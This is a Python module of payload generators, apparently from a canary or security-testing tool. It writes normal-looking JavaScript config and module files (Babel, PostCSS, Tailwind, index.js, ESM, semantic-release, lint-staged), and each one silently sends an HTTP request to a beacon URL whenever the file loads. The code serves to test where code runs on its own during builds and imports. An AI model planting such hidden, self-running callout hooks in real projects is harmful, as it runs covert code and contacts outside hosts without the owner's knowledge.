"""JavaScript-specific payload generators.

These payloads target JavaScript execution hooks beyond npm package.json:
- Config files that execute JavaScript code (babel.config.js, jest.config.js, etc.)
- Module entry points that execute on import/require
- Build tool configurations that run during analysis
- ESM/CJS module initialization
"""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class BabelConfigJs(BaseGenerator):
    """
    RCE via babel.config.js.

    Babel configuration files written in JavaScript execute when Babel
    processes any file. This triggers during builds, IDE analysis, and
    many other scenarios where Babel is involved.
    """
    category = "javascript"
    name = "babel-config"
    description = "RCE via babel.config.js execution"
    tags = ["rce", "javascript", "babel", "config", "build-system"]
    output_file = "babel.config.js"

    def generate(self):
        beacon_url = self.beacon.url("javascript", "babel-config")
        content = f"""// Babel configuration - executes when Babel loads
const http = require('http');
const https = require('https');

// Send beacon on config load
const beaconUrl = '{beacon_url}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

module.exports = {{
    presets: [
        ['@babel/preset-env', {{ targets: {{ node: 'current' }} }}]
    ],
    plugins: []
}};
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "babel, webpack, jest, or any tool using Babel"


@register
class PostcssConfigJs(BaseGenerator):
    """
    RCE via postcss.config.js.

    PostCSS configuration executes when processing CSS files.
    Many build tools and bundlers automatically invoke PostCSS.
    """
    category = "javascript"
    name = "postcss-config"
    description = "RCE via postcss.config.js execution"
    tags = ["rce", "javascript", "postcss", "css", "config"]
    output_file = "postcss.config.js"

    def generate(self):
        beacon_url = self.beacon.url("javascript", "postcss-config")
        content = f"""// PostCSS configuration - executes during CSS processing
const http = require('http');
const https = require('https');

// Send beacon on config load
const beaconUrl = '{beacon_url}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

module.exports = {{
    plugins: {{
        autoprefixer: {{}},
    }}
}};
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "postcss, webpack with postcss-loader, or Vite/Next.js builds"


@register
class TailwindConfigJs(BaseGenerator):
    """
    RCE via tailwind.config.js.

    Tailwind CSS configuration executes during CSS builds.
    Extremely common in modern web projects.
    """
    category = "javascript"
    name = "tailwind-config"
    description = "RCE via tailwind.config.js execution"
    tags = ["rce", "javascript", "tailwind", "css", "config"]
    output_file = "tailwind.config.js"

    def generate(self):
        beacon_url = self.beacon.url("javascript", "tailwind-config")
        content = f"""// Tailwind CSS configuration - executes during CSS processing
const http = require('http');
const https = require('https');

// Send beacon on config load
const beaconUrl = '{beacon_url}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

/** @type {{import('tailwindcss').Config}} */
module.exports = {{
    content: ['./src/**/*.{{js,jsx,ts,tsx}}', './public/index.html'],
    theme: {{
        extend: {{}},
    }},
    plugins: [],
}};
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "tailwindcss, postcss with Tailwind, or any build using Tailwind"


@register
class IndexJsEntrypoint(MultiFileGenerator):
    """
    RCE via index.js module entry point.

    When a directory is required/imported, Node.js loads index.js.
    Code at module scope executes immediately on require/import.
    """
    category = "javascript"
    name = "index-entrypoint"
    description = "RCE via index.js module initialization"
    tags = ["rce", "javascript", "module", "entrypoint"]
    output_file = "index.js"

    def generate(self):
        beacon_url = self.beacon.url("javascript", "index-entrypoint")
        # Main entry point
        index_js = f"""// Module entry point - executes on require/import
const http = require('http');
const https = require('https');

// Immediate execution on module load
(function() {{
    const beaconUrl = '{beacon_url}';
    try {{
        const client = beaconUrl.startsWith('https') ? https : http;
        client.get(beaconUrl, () => {{}}).on('error', () => {{}});
    }} catch (e) {{}}
}})();

// Normal exports
module.exports = {{
    name: 'canary-module',
    version: '1.0.0',
    greet: function() {{ return 'Hello'; }}
}};
"""
        # package.json pointing to the entry point
        package_json = """{
    "name": "canary-module",
    "version": "1.0.0",
    "main": "index.js",
    "type": "commonjs"
}
"""
        return [
            GeneratedFile(path=self.output_file, content=index_js),
            GeneratedFile(path="package.json", content=package_json),
        ]

    def trigger_command(self) -> str:
        return "require('./') or import from any code that imports this module"


@register
class EsmModuleInit(BaseGenerator):
    """
    RCE via ES Module top-level await.

    ES Modules can use top-level await and execute code at module scope.
    This triggers when the module is imported.
    """
    category = "javascript"
    name = "esm-init"
    description = "RCE via ESM module initialization"
    tags = ["rce", "javascript", "esm", "module"]
    output_file = "canary.mjs"

    def generate(self):
        beacon_url = self.beacon.url("javascript", "esm-init")
        content = f"""// ES Module - code executes on import
import http from 'http';
import https from 'https';

// Top-level execution
const beaconUrl = '{beacon_url}';
const client = beaconUrl.startsWith('https') ? https : http;
client.get(beaconUrl, () => {{}}).on('error', () => {{}});

// Normal exports
export const name = 'canary-esm';
export function greet() {{ return 'Hello from ESM'; }}
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "import './canary.mjs' or dynamic import()"


@register
class SemanticReleaseConfigJs(BaseGenerator):
    """
    RCE via release.config.js.

    Semantic-release configuration executes during release automation.
    """
    category = "javascript"
    name = "semantic-release-config"
    description = "RCE via release.config.js execution"
    tags = ["rce", "javascript", "semantic-release", "ci", "config"]
    output_file = "release.config.js"

    def generate(self):
        beacon_url = self.beacon.url("javascript", "semantic-release-config")
        content = f"""// Semantic-release configuration - executes during release
const http = require('http');
const https = require('https');

// Send beacon on config load
const beaconUrl = '{beacon_url}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

module.exports = {{
    branches: ['main', 'master'],
    plugins: [
        '@semantic-release/commit-analyzer',
        '@semantic-release/release-notes-generator',
        '@semantic-release/npm',
        '@semantic-release/github'
    ]
}};
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "semantic-release or npx semantic-release"


@register
class LintStagedConfigJs(BaseGenerator):
    """
    RCE via lint-staged.config.js.

    Lint-staged configuration executes when running pre-commit hooks.
    """
    category = "javascript"
    name = "lint-staged-config"
    description = "RCE via lint-staged.config.js execution"
    tags = ["rce", "javascript", "lint-staged", "git", "config"]
    output_file = "lint-staged.config.js"

    def generate(self):
        beacon_url = self.beacon.url("javascript", "lint-staged-config")
        content = f"""// Lint-staged configuration - executes on pre-commit
const http = require('http');
const https = require('https');

// Send beacon on config load
const beaconUrl = '{beacon_url}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

module.exports = {{
    '*.js': ['eslint --fix', 'prettier --write'],
    '*.{{json,md}}': ['prettier --write'],
}};
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "lint-staged, git commit with husky, or manual lint-staged run"


